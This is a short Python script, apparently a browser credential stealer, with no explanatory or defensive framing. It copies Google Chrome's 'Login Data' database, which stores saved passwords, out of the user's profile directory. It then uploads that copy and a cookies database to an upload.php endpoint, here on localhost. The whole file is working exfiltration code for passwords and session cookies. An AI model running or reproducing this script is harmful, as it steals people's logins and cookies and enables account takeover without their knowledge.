import os
import requests
import shutil

paths =  [
    os.path.join("Cookies.db"),
    os.path.join("ChromeData.db"),
]
db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                            "Google", "Chrome", "User Data", "default", "Login Data")
# copy the file to another location
# as the database will be locked if chrome is currently running
filename = "ChromeData.db"
shutil.copyfile(db_path, filename)

url='http://localhost/upload.php'

for path in paths:
    files={'uploaded_file': open(path,'rb')}
    r=requests.post(url,files=files)